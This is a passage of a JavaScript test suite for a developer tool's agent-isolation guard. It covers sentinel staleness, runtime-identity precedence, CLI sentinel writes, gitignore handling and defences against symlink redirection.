    // ambient env leakage from the CURRENT test process (repo hermeticity
    // rule: an ambient GSD_ env var must never redirect a test's outcome).
    savedGsdRuntime = process.env.GSD_RUNTIME;
    delete process.env.GSD_RUNTIME;
  });

  after(() => {
    cleanup(harnessProject);
    if (savedGsdRuntime === undefined) delete process.env.GSD_RUNTIME;
    else process.env.GSD_RUNTIME = savedGsdRuntime;
  });

  function fixedClock(nowMs) {
    return { now: () => nowMs };
  }

  test('sentinel exactly at SENTINEL_STALE_MS - 1 is still FRESH (trusted)', (t) => {
    const writtenAt = 1_000_000;
    writeSentinel(harnessProject, { isolation: 'none', writtenAt });
    t.after(() => cleanup(path.join(harnessProject, '.gsd')));
    const state = guardModule.resolveIsolationState(harnessProject, { clock: fixedClock(writtenAt + SENTINEL_STALE_MS - 1) });
    assert.equal(state.isolation, 'none', 'still within the trust window — must use the sentinel, not the registry fallback');
  });

  test('sentinel exactly AT SENTINEL_STALE_MS is STALE (age > threshold is the only fresh condition)', (t) => {
    const writtenAt = 1_000_000;
    writeSentinel(harnessProject, { isolation: 'none', writtenAt });
    t.after(() => cleanup(path.join(harnessProject, '.gsd')));
    const state = guardModule.resolveIsolationState(harnessProject, { clock: fixedClock(writtenAt + SENTINEL_STALE_MS) });
    // Registry fallback for this project resolves harness-worktree (claude,
    // no workflow.use_worktrees:false) — proves the sentinel's 'none' was
    // NOT trusted at exactly the boundary.
    assert.equal(state.isolation, 'harness-worktree');
  });

  test('sentinel at SENTINEL_STALE_MS + 1 is STALE', (t) => {
    const writtenAt = 1_000_000;
    writeSentinel(harnessProject, { isolation: 'none', writtenAt });
    t.after(() => cleanup(path.join(harnessProject, '.gsd')));
    const state = guardModule.resolveIsolationState(harnessProject, { clock: fixedClock(writtenAt + SENTINEL_STALE_MS + 1) });
    assert.equal(state.isolation, 'harness-worktree');
  });
});

describe('gsd-agent-isolation-guard.js: #3566 — per-install .gsd-runtime marker rung (in-process)', () => {
  // Precedence under the fix: GSD_RUNTIME > config.json `runtime` > the per-install
  // marker at <install>/gsd-core/.gsd-runtime > ~/.gsd/defaults.json `runtime`.
  //
  // The marker is __dirname-relative in production (hooks/ sits beside gsd-core/ in
  // every install tree — the same sibling assumption the hook's own
  // require('../gsd-core/bin/lib/…') already makes), so a spawned hook in this dev
  // tree (which has no marker) can never exercise the rung. These tests require the
  // module in-process and drive the marker through the same
  // _setInstallRuntimeMarkerForTests seam src/model-resolver.cts established for
  // #2297 — null simulates a dev tree / pre-#2297 install with no marker file.
  const guardModule = require('../hooks/gsd-agent-isolation-guard.js');
  const { resolveRuntimeNameFromCandidates } = require('../gsd-core/bin/lib/runtime-name-policy.cjs');

  // Distinct canonical runtimes so the precedence oracle is unambiguous.
  const IDENTITY_POOL = ['claude', 'codex', 'windsurf', 'opencode'];

  let savedHome;
  let savedUserProfile;
  let savedGsdHome;
  let savedGsdRuntime;
  let markerProject; // scaffold-shaped config ({}), per #2840's no-runtime-key template

  // Per-test world: install marker (seam), HOME containing an optional defaults.json,
  // GSD_RUNTIME. resolveRuntimeIdentity resolves the defaults rung through
  // os.homedir() at call time, so redirecting HOME — mirrored onto USERPROFILE for
  // Windows, exactly as runHook documents above — pins it hermetically.
  function setWorld(t, { marker = null, defaultsRuntime = null, envRuntime = undefined }) {
    guardModule._setInstallRuntimeMarkerForTests(marker);
    const home = mkProject('gsd-aig-3566-home-');
    if (defaultsRuntime !== null) {
      fs.mkdirSync(path.join(home, '.gsd'), { recursive: true });
      fs.writeFileSync(path.join(home, '.gsd', 'defaults.json'), JSON.stringify({ runtime: defaultsRuntime }));
    }
    process.env.HOME = home;
    process.env.USERPROFILE = home;
    process.env.GSD_HOME = home; // #5017: the store root
    if (envRuntime === undefined) delete process.env.GSD_RUNTIME;
    else process.env.GSD_RUNTIME = envRuntime;
    t.after(() => {
      cleanup(home);
      guardModule._setInstallRuntimeMarkerForTests(null);
    });
  }

  function identity(proj = markerProject) {
    const configPath = path.join(proj, '.planning', 'config.json');
    return guardModule.resolveRuntimeIdentity(proj, configPath, resolveRuntimeNameFromCandidates);
  }

  before(() => {
    savedHome = process.env.HOME;
    savedUserProfile = process.env.USERPROFILE;
    savedGsdHome = process.env.GSD_HOME;
    savedGsdRuntime = process.env.GSD_RUNTIME;
    markerProject = mkProject('gsd-aig-3566-');
    // Mirrors gsd-core/templates/config.json exactly: no `runtime` key — the COMMON
    // scaffold shape since #2840 stopped copying runtime into project configs.
    writeConfig(markerProject, JSON.stringify({}));
  });

  after(() => {
    cleanup(markerProject);
    if (savedHome === undefined) delete process.env.HOME;
    else process.env.HOME = savedHome;
    if (savedUserProfile === undefined) delete process.env.USERPROFILE;
    else process.env.USERPROFILE = savedUserProfile;
    if (savedGsdHome === undefined) delete process.env.GSD_HOME;
    else process.env.GSD_HOME = savedGsdHome;
    if (savedGsdRuntime === undefined) delete process.env.GSD_RUNTIME;
    else process.env.GSD_RUNTIME = savedGsdRuntime;
    guardModule._setInstallRuntimeMarkerForTests(null);
  });

  test('#3566: per-install marker outranks host-wide defaults — two-runtime machine enforces instead of going inert', (t) => {
    // The exact issue scenario: a Codex install ran last (defaults.json says codex),
    // the Claude install's own marker says claude, the project scaffolded without a
    // runtime key, GSD_RUNTIME unset. Pre-fix the guard resolved codex confidently
    // and silently went inert; post-fix it resolves claude and DEMANDS the flag.
    setWorld(t, { marker: 'claude', defaultsRuntime: 'codex' });
    const decision = guardModule.evaluateDispatch(
      { tool_name: 'Agent', tool_input: { subagent_type: 'gsd-executor' }, cwd: markerProject },
    );
    assert.equal(decision.action, 'block', 'must resolve claude → harness-worktree and demand the isolation param');
    // (The block REASON's "names the exact parameter to add" property is already
    // pinned by the pre-existing #3045 row 'reason names the exact parameter to
    // add' — no new raw-text matching here, per CONTRIBUTING's test-output rule.)
  });

  test('#3566: marker rung returns confident claude above codex defaults (identity contract)', (t) => {
    setWorld(t, { marker: 'claude', defaultsRuntime: 'codex' });
    assert.deepEqual(identity(), { runtimeId: 'claude', confident: true });
  });

  test('#3566: explicit config.json runtime still outranks the install marker', (t) => {
    const proj = mkProject('gsd-aig-3566-cfg-');
    writeConfig(proj, JSON.stringify({ runtime: 'codex' }));
    t.after(() => cleanup(proj));
    setWorld(t, { marker: 'claude' });
    assert.deepEqual(identity(proj), { runtimeId: 'codex', confident: true });
    const decision = guardModule.evaluateDispatch(
      { tool_name: 'Agent', tool_input: { subagent_type: 'gsd-executor' }, cwd: proj },
    );
    assert.equal(decision.action, 'allow', 'codex dispatch isolation is not harness-worktree — the explicit config override is respected');
  });

  test('#3566: GSD_RUNTIME env still outranks the install marker', (t) => {
    setWorld(t, { marker: 'claude', envRuntime: 'windsurf' });
    assert.deepEqual(identity(), { runtimeId: 'windsurf', confident: true });
  });

  test('#3566: empty marker is no signal — falls through to the defaults rung', (t) => {
    setWorld(t, { marker: '', defaultsRuntime: 'claude' });
    assert.deepEqual(identity(), { runtimeId: 'claude', confident: true });
  });

  test('#3566: whitespace-only marker is no signal', (t) => {
    setWorld(t, { marker: '   ', defaultsRuntime: 'claude' });
    assert.deepEqual(identity(), { runtimeId: 'claude', confident: true });
  });

  test('#3566: marker value canonicalized through runtime-name-policy', (t) => {
    setWorld(t, { marker: 'claude-code' });
    assert.deepEqual(identity(), { runtimeId: 'claude', confident: true });
  });

  test('#3566: unknown marker value degrades to inert via registry miss, mirroring every other rung', (t) => {
    setWorld(t, { marker: 'not-a-runtime' });
    assert.deepEqual(identity(), { runtimeId: 'not-a-runtime', confident: true }, 'future-runtime tolerance passthrough');
    const configPath = path.join(markerProject, '.planning', 'config.json');
    assert.deepEqual(
      guardModule.resolveRegistryIsolation(markerProject, configPath),
      { isolation: 'none', harnessFlag: null },
      'the SPECIFIC degraded verdict — not merely survival',
    );
    const decision = guardModule.evaluateDispatch(
      { tool_name: 'Agent', tool_input: { subagent_type: 'gsd-executor' }, cwd: markerProject },
    );
    assert.equal(decision.action, 'allow');
  });

  test('#3566: absent marker preserves the #3045 defaults.json confidence rung', (t) => {
    setWorld(t, { marker: null, defaultsRuntime: 'claude' });
    assert.deepEqual(identity(), { runtimeId: 'claude', confident: true });
    const decision = guardModule.evaluateDispatch(
      { tool_name: 'Agent', tool_input: { subagent_type: 'gsd-executor' }, cwd: markerProject },
    );
    assert.equal(decision.action, 'block', 'single-runtime default install still enforces (#3045 BLOCKER 2 part B)');
  });

  test('#3566: no-signal case still degrades to inert, never a guessed runtime', (t) => {
    setWorld(t, { marker: null });
    assert.deepEqual(identity(), { runtimeId: null, confident: false });
    const decision = guardModule.evaluateDispatch(
      { tool_name: 'Agent', tool_input: { subagent_type: 'gsd-executor' }, cwd: markerProject },
    );
    assert.equal(decision.action, 'allow');
  });

  test('#3566 property: precedence chain is a total order over arbitrary signal subsets', (t) => {
    const proj = mkProject('gsd-aig-3566-prop-');
    const home = mkProject('gsd-aig-3566-prophome-');
    fs.mkdirSync(path.join(home, '.gsd'), { recursive: true });
    const defaultsPath = path.join(home, '.gsd', 'defaults.json');
    const configPath = path.join(proj, '.planning', 'config.json');
    process.env.HOME = home;
    process.env.USERPROFILE = home;
    process.env.GSD_HOME = home; // #5017: the store root
    t.after(() => {
      cleanup(proj);
      cleanup(home);
      guardModule._setInstallRuntimeMarkerForTests(null);
    });

    fc.assert(fc.property(
      fc.uniqueArray(fc.constantFrom(...IDENTITY_POOL), { minLength: 4, maxLength: 4 }),
      fc.tuple(fc.boolean(), fc.boolean(), fc.boolean(), fc.boolean()),
      (perm, actives) => {
        // perm (a uniqueArray over the exact 4-runtime pool) assigns DISTINCT
        // canonical runtimes to the four rungs; actives[i] selects whether rung i
        // carries a value at all. Distinctness makes the oracle unambiguous: the
        // winner is the first ACTIVE rung in precedence order env > config >
        // marker > defaults.
        const [envV, cfgV, mkV, defV] = perm;
        const [envOn, cfgOn, mkOn, defOn] = actives;
        if (envOn) process.env.GSD_RUNTIME = envV;
        else delete process.env.GSD_RUNTIME;
        writeConfig(proj, cfgOn ? JSON.stringify({ runtime: cfgV }) : JSON.stringify({}));
        guardModule._setInstallRuntimeMarkerForTests(mkOn ? mkV : null);
        if (defOn) fs.writeFileSync(defaultsPath, JSON.stringify({ runtime: defV }));
        else fs.writeFileSync(defaultsPath, JSON.stringify({})); // no `runtime` key = no signal from the rung

        const expected = envOn ? envV : cfgOn ? cfgV : mkOn ? mkV : defOn ? defV : null;
        const id = guardModule.resolveRuntimeIdentity(proj, configPath, resolveRuntimeNameFromCandidates);
        if (expected === null) {
          assert.equal(id.runtimeId, null);
          assert.equal(id.confident, false);
        } else {
          assert.deepEqual(id, { runtimeId: expected, confident: true });
        }
      },
    ));
  });
});

// Folded from tests/fix-3045-dispatch-isolation-resolver.test.cjs (#3333 wave
// 1, test-only consolidation — no behavior change). These describe blocks
// cover the sentinel WRITE side: `gsd-tools.cjs query dispatch-isolation`
// (routeDispatchIsolation) persists the resolved isolation decision as an
// unconditional side effect of resolving it, and `record-dispatch-isolation`
// (routeRecordDispatchIsolation) is the explicit fallback/testable primitive
// sharing the same atomic-write implementation. Every test here drives the
// REAL gsd-tools.cjs CLI (via runGsdTools) and asserts on the sentinel file
// it actually wrote, parsed as JSON.
describe('#3045 CORE REDESIGN — dispatch-isolation records as an unconditional side effect', () => {
  test('a plain --raw query with no explicit isolation-record verb still writes the sentinel', (t) => {
    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    assert.equal(fs.existsSync(sentinelFile(dir)), false, 'precondition: no sentinel yet');
    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '7'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(result.output.trim(), 'harness-worktree');

    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree');
    assert.equal(sentinel.harness_flag, 'isolation="worktree"');
    assert.equal(sentinel.phase, '7');
    assert.equal(sentinel.plan, null);
    assert.equal(typeof sentinel.written_at, 'number');
  });

  test('--json output and the recorded sentinel agree on isolation + harnessFlag', (t) => {
    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--json', '--phase', '3', '--plan', 'plan-b'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);
    const parsed = JSON.parse(result.output);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, parsed.isolation);
    assert.equal(sentinel.harness_flag, parsed.harnessFlag);
    assert.equal(sentinel.phase, '3');
    assert.equal(sentinel.plan, 'plan-b');
  });

  test('--force-isolation none overrides a naturally-resolved harness-worktree host and clears harnessFlag', (t) => {
    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '4', '--force-isolation', 'none'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);
    // routeDispatchIsolation's own stdout still reflects the FORCED value.
    assert.equal(result.output.trim(), 'none');

    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none');
    assert.equal(sentinel.harness_flag, null);
  });

  test('an invalid --force-isolation value is ignored, not applied', (t) => {
    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--force-isolation', 'bogus-mode'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(result.output.trim(), 'harness-worktree');
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree');
  });

  test('#3045 BLOCKER 1 — a later, plan-scoped call overwrites an earlier phase-only sentinel atomically', (t) => {
    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    // Phase-level resolve (as the "Resolve ISOLATION" step performs it).
    runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '9'], dir, isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }));
    assert.equal(readSentinelRaw(dir).plan, null);

    // Per-plan gate degrades THIS plan to sequential (submodule intersection).
    const r = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '9', '--plan', 'plan-sub', '--force-isolation', 'none'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(r.success, true, r.error);

    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none', 'the plan-scoped degrade must win over the stale phase-level record');
    assert.equal(sentinel.plan, 'plan-sub');
    assert.equal(sentinel.phase, '9');
  });

  test('the sentinel round-trips through the real reader (hooks/lib/isolation-sentinel.js)', (t) => {
    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '2', '--plan', 'p1'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    const read = readSentinel(dir);
    assert.equal(read.present, true);
    assert.equal(read.stale, false);
    assert.equal(read.malformed, false);
    assert.equal(read.isolation, 'harness-worktree');
    assert.equal(read.harnessFlag, 'isolation="worktree"');
    assert.equal(read.phase, '2');
    assert.equal(read.plan, 'p1');
  });

  test('dispatch sentinel stays ignored in a project without a root ignore rule (#5086)', (t) => {
    const dir = createFixture({ prefix: 'gsd-5086-ignore-', git: true, planning: true, projectDoc: true });
    t.after(() => cleanup(dir));
    // Give the project a fork base at HEAD. Without one the resolver re-derives
    // the #683 base-check degrade (`fork-ref-unknown`, #4222) and records `none`;
    // this test is about the ignore rule, so keep it on the natural capability.
    const forkBase = runGit(['update-ref', 'refs/remotes/origin/HEAD', 'HEAD'], {
      cwd: dir, timeoutMs: GIT_FIXTURE_TIMEOUT_MS,
    });
    assert.equal(forkBase.exitCode, 0, forkBase.stderr);
    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--raw'], dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree');

    const status = runGit(['status', '--short', '--', '.gsd'], {
      cwd: dir, timeoutMs: GIT_FIXTURE_TIMEOUT_MS,
    });
    assert.equal(status.exitCode, 0, status.stderr);
    assert.equal(status.stdout.trim(), '', 'the sentinel must not appear in git status');
  });

  test('a second dispatch leaves the new local ignore file unchanged (#5086)', (t) => {
    const dir = createTempProject('gsd-5086-idempotent-');
    t.after(() => cleanup(dir));
    const env = isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } });
    const ignorePath = path.join(dir, '.gsd', '.gitignore');

    for (let i = 0; i < 2; i++) {
      const result = runGsdTools(['query', 'dispatch-isolation', '--raw'], dir, env);
      assert.equal(result.success, true, result.error);
      assert.equal(fs.readFileSync(ignorePath, 'utf8'), '*\n');
      assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree');
    }
  });

  test('dispatch sentinel preserves an existing local ignore file (#5086)', (t) => {
    const dir = createFixture({ prefix: 'gsd-5086-existing-', git: true, planning: true, projectDoc: true });
    t.after(() => cleanup(dir));
    const gsdDir = path.join(dir, '.gsd');
    fs.mkdirSync(gsdDir);
    const ignorePath = path.join(gsdDir, '.gitignore');
    fs.writeFileSync(ignorePath, '!keep.txt\n');
    fs.writeFileSync(path.join(gsdDir, 'keep.txt'), 'keep\n');

    const env = isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } });
    for (let i = 0; i < 2; i++) {
      const result = runGsdTools(['query', 'dispatch-isolation', '--raw'], dir, env);
      assert.equal(result.success, true, result.error);
    }
    const ignoreText = fs.readFileSync(ignorePath, 'utf8');
    assert.ok(ignoreText.startsWith('!keep.txt\n'));
    assert.equal(ignoreText.match(/# gsd-core dispatch sentinel/g)?.length, 1);

    const status = runGit(['status', '--short', '--untracked-files=all', '--', '.gsd'], {
      cwd: dir, timeoutMs: GIT_FIXTURE_TIMEOUT_MS,
    });
    assert.equal(status.exitCode, 0, status.stderr);
    assert.equal(status.stdout.trim(), '?? .gsd/keep.txt');
  });

  test('an unusable local ignore file does not prevent recording isolation (#5086)', (t) => {
    const dir = createTempProject('gsd-5086-ignore-error-');
    t.after(() => cleanup(dir));
    const ignorePath = path.join(dir, '.gsd', '.gitignore');
    fs.mkdirSync(ignorePath, { recursive: true });

    const result = runGsdTools(
      ['query', 'record-dispatch-isolation', '--isolation', 'none', '--json'], dir,
      isolatedEnv({ home: dir }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(JSON.parse(result.output).recorded, true);
    assert.equal(readSentinelRaw(dir).isolation, 'none');
  });

  test('a symlinked .gsd directory cannot redirect sentinel writes (#5086)', (t) => {
    const dir = createTempProject('gsd-5086-linked-dir-');
    const outside = createTempDir('gsd-5086-outside-');
    t.after(() => { cleanup(dir); cleanup(outside); });
    try {
      fs.symlinkSync(outside, path.join(dir, '.gsd'), 'junction');
    } catch (err) {
      if (['EPERM', 'EACCES', 'ENOTSUP'].includes(err.code)) return t.skip(`symlink unavailable: ${err.code}`);
      throw err;
    }

    const result = runGsdTools(
      ['query', 'record-dispatch-isolation', '--isolation', 'none', '--json'], dir,
      isolatedEnv({ home: dir }),
    );
    assert.equal(result.success, true, result.error);
    const recorded = JSON.parse(result.output);
    assert.equal(recorded.recorded, false);
    assert.match(recorded.error, /sentinel directory is a symlink/);
    assert.equal(fs.readdirSync(outside).length, 0);
  });

  for (const form of ['--raw', '--json']) {
    test(`dispatch-isolation ${form}: a failed write warns on stderr and leaves status and stdout as they are (#7876)`, (t) => {
      const healthy = createTempProject('gsd-7876-healthy-');
      const dir = createTempProject('gsd-7876-linked-dir-');
      const outside = createTempDir('gsd-7876-outside-');
      t.after(() => { cleanup(healthy); cleanup(dir); cleanup(outside); });
      try {
        fs.symlinkSync(outside, path.join(dir, '.gsd'), 'junction');
      } catch (err) {
        if (['EPERM', 'EACCES', 'ENOTSUP'].includes(err.code)) return t.skip(`symlink unavailable: ${err.code}`);
        throw err;
      }
      const call = (cwd) => runGsdToolsCaptured(
        ['query', 'dispatch-isolation', form], cwd,
        isolatedEnv({ home: cwd, override: { GSD_RUNTIME: 'claude' } }),
      );
      const answer = (stdout) => {
        if (form !== '--json') return stdout;
        const { decidedAt: _time, ...rest } = JSON.parse(stdout);
        return rest;
      };

      const written = call(healthy);
      assert.equal(written.exitCode, 0, written.stderr);
      assert.equal(written.stderr, '');

      const failed = call(dir);
      assert.equal(failed.exitCode, 0, failed.stderr);
      assert.deepEqual(answer(failed.stdout), answer(written.stdout));
      assert.match(
        failed.stderr,
        /^warning: dispatch-isolation: the decision was not recorded \([^\n]*sentinel directory is a symlink[^\n]*\); an older record can stay in force\n$/,
      );
      assert.equal(fs.readdirSync(outside).length, 0);
    });
  }

  test('dispatch-isolation: a failed write warns on one line when the error text holds control characters (#7876)', (t) => {
    if (process.platform === 'win32') return t.skip('Windows forbids a line break and an escape character in a file name');
    const parent = createTempDir('gsd-7876-control-');
    t.after(() => cleanup(parent));
    const dir = path.join(parent, 'a\nb\u001bc');
    fs.mkdirSync(path.join(dir, '.planning'), { recursive: true });
    // A folder at the record's path: the rename fails, and the file system error holds the path.
    fs.mkdirSync(path.join(dir, '.gsd', 'dispatch-isolation-sentinel.json'), { recursive: true });

    const result = runGsdToolsCaptured(
      ['query', 'dispatch-isolation', '--raw'], dir,
      isolatedEnv({ home: parent, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.exitCode, 0, result.stderr);
    assert.match(result.stderr, /^warning: dispatch-isolation: the decision was not recorded \(\P{Cc}*\\u001b\P{Cc}*\); an older record can stay in force\n$/u);
  });

  test('dispatch-isolation: a failed keyed write warns, with the same status and stdout (#7876)', (t) => {
    const healthy = createTempProject('gsd-7876-keyed-healthy-');
    const dir = createTempProject('gsd-7876-keyed-blocked-');
    t.after(() => { cleanup(healthy); cleanup(dir); });
    // A folder at the keyed record's path: only that write fails.
    fs.mkdirSync(path.join(dir, '.gsd', 'dispatch-isolation', '7.json'), { recursive: true });
    const call = (cwd) => runGsdToolsCaptured(
      ['query', 'dispatch-isolation', '--raw', '--phase', '7'], cwd,
      isolatedEnv({ home: cwd, override: { GSD_RUNTIME: 'claude' } }),
    );

    const written = call(healthy);
    assert.equal(written.exitCode, 0, written.stderr);
    assert.equal(written.stderr, '');

    const failed = call(dir);
    assert.equal(failed.exitCode, 0, failed.stderr);
    assert.equal(failed.stdout, written.stdout);
    assert.equal(failed.stderr, 'warning: dispatch-isolation: the record for this phase or plan was not saved\n');
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree');
  });

  test('a symlinked local ignore file cannot redirect writes (#5086)', (t) => {
    const dir = createTempProject('gsd-5086-linked-ignore-');
    const outside = createTempDir('gsd-5086-ignore-target-');
    t.after(() => { cleanup(dir); cleanup(outside); });
    const ignoreDir = path.join(dir, '.gsd');
    fs.mkdirSync(ignoreDir);
    const target = path.join(outside, 'target.txt');
    fs.writeFileSync(target, 'unchanged\n');
    try {
      fs.symlinkSync(target, path.join(ignoreDir, '.gitignore'), 'file');
    } catch (err) {
      if (['EPERM', 'EACCES', 'ENOTSUP'].includes(err.code)) return t.skip(`symlink unavailable: ${err.code}`);
      throw err;
    }

    const result = runGsdTools(
      ['query', 'record-dispatch-isolation', '--isolation', 'none', '--json'], dir,
      isolatedEnv({ home: dir }),
    );
    assert.equal(result.success, true, result.error);
    const recorded = JSON.parse(result.output);
    assert.equal(recorded.recorded, false);
    assert.match(recorded.error, /sentinel ignore file is a symlink/);
    assert.equal(fs.readFileSync(target, 'utf8'), 'unchanged\n');
    assert.equal(fs.existsSync(sentinelFile(dir)), false);
  });

  // #3737 — the project-level opt-out (workflow.use_worktrees === false) is
  // decided by the workflow shell AFTER the resolve, so pre-fix any plain
  // re-query re-persisted the naturally-resolved host capability over the
  // mandated `--force-isolation none` record, and the guard then denied the
  // sequential dispatch the config explicitly asked for.
  function writeUseWorktrees(dir, value) {
    fs.writeFileSync(
      path.join(dir, '.planning', 'config.json'),
      JSON.stringify({ runtime: 'claude', workflow: { use_worktrees: value } }),
    );
  }

  test('#3737: use_worktrees=false — a plain re-query records none and does not clobber the forced record', (t) => {
    const dir = createTempProject('gsd-3737-optout-');
    t.after(() => cleanup(dir));
    writeUseWorktrees(dir, false);

    const forced = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--force-isolation', 'none'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(forced.success, true, forced.error);
    assert.equal(forced.output.trim(), 'none');

    // The workflow's own re-record step, then the plain re-query that pre-fix
    // flipped the sentinel back to harness-worktree (#3737 reproduction).
    const requery = runGsdTools(
      ['query', 'dispatch-isolation', '--raw'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(requery.success, true, requery.error);
    assert.equal(requery.output.trim(), 'none', '#3737: the opt-out must win on every host');
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none', '#3737: a plain re-query must not re-persist the host capability over the opt-out');
    assert.equal(sentinel.harness_flag, null);
  });

  test('#3737: use_worktrees=false resolves and records none on the first plain query (--json agrees)', (t) => {
    const dir = createTempProject('gsd-3737-optout-');
    t.after(() => cleanup(dir));
    writeUseWorktrees(dir, false);

    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--json'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);
    const parsed = JSON.parse(result.output);
    assert.equal(parsed.isolation, 'none');
    assert.equal(parsed.harnessFlag, null);
    assert.equal(parsed.exec, null);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none');
    assert.equal(sentinel.harness_flag, null);
  });

  test('#3737: use_worktrees=true keeps the natural harness-worktree record', (t) => {
    const dir = createTempProject('gsd-3737-optout-');
    t.after(() => cleanup(dir));
    writeUseWorktrees(dir, true);

    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--raw'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(result.output.trim(), 'harness-worktree');
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree');
  });

  test('#3737: a non-boolean "false" string is not an opt-out (strict === false)', (t) => {
    const dir = createTempProject('gsd-3737-optout-');
    t.after(() => cleanup(dir));
    writeUseWorktrees(dir, 'false');

    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--raw'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(result.output.trim(), 'harness-worktree', 'a string "false" must degrade to the default (worktrees on), never coerce');
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree');
  });

  // #3963 — the opt-out read must see the value config-get sees. Under
  // GSD_WORKSTREAM, config-get merges the ROOT config into the workstream
  // config (#2714 inheritance); the resolver's raw single-file read saw only
  // the workstream file, so a root-level use_worktrees=false was invisible
  // and the #3737 clobber resurfaced on every workstream-scoped run.
  test('#3963: root use_worktrees=false is inherited under GSD_WORKSTREAM', (t) => {
    const dir = createTempProject('gsd-3963-ws-');
    t.after(() => cleanup(dir));
    fs.writeFileSync(
      path.join(dir, '.planning', 'config.json'),
      JSON.stringify({ runtime: 'claude', workflow: { use_worktrees: false } }),
    );
    fs.mkdirSync(path.join(dir, '.planning', 'workstreams', 'alpha'), { recursive: true });
    fs.writeFileSync(
      path.join(dir, '.planning', 'workstreams', 'alpha', 'config.json'),
      JSON.stringify({ model_profile: 'balanced' }),
    );

    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--raw'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_WORKSTREAM: 'alpha' } }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(result.output.trim(), 'none',
      '#3963: the root opt-out must be inherited under a workstream, matching config-get');
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none');
    assert.equal(sentinel.harness_flag, null);
  });

  test('#3963: the workstream\'s own key wins over the root\'s', (t) => {
    const dir = createTempProject('gsd-3963-ws2-');
    t.after(() => cleanup(dir));
    fs.writeFileSync(
      path.join(dir, '.planning', 'config.json'),
      JSON.stringify({ runtime: 'claude', workflow: { use_worktrees: false } }),
    );
    fs.mkdirSync(path.join(dir, '.planning', 'workstreams', 'alpha'), { recursive: true });
    fs.writeFileSync(
      path.join(dir, '.planning', 'workstreams', 'alpha', 'config.json'),
      JSON.stringify({ workflow: { use_worktrees: true } }),
    );

    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--raw'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_WORKSTREAM: 'alpha' } }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(result.output.trim(), 'harness-worktree',
      '#3963: inheritance, not root-override — the workstream\'s own true must win');
  });

  test('#3963 parity: dispatch-isolation agrees with config-get on the same fixtures', () => {
    // Generative-fix-divergence guard (#3963 review): the resolver's raw read
    // and config-get's merged read must answer identically on shared shapes.
    const cases = [
      { root: { workflow: { use_worktrees: false } }, ws: { model_profile: 'balanced' } },
      { root: { workflow: { use_worktrees: false } }, ws: { workflow: { use_worktrees: true } } },
      { root: { runtime: 'claude' }, ws: { workflow: { use_worktrees: false } } },
      { root: { runtime: 'claude' }, ws: { runtime: 'claude' } },
    ];
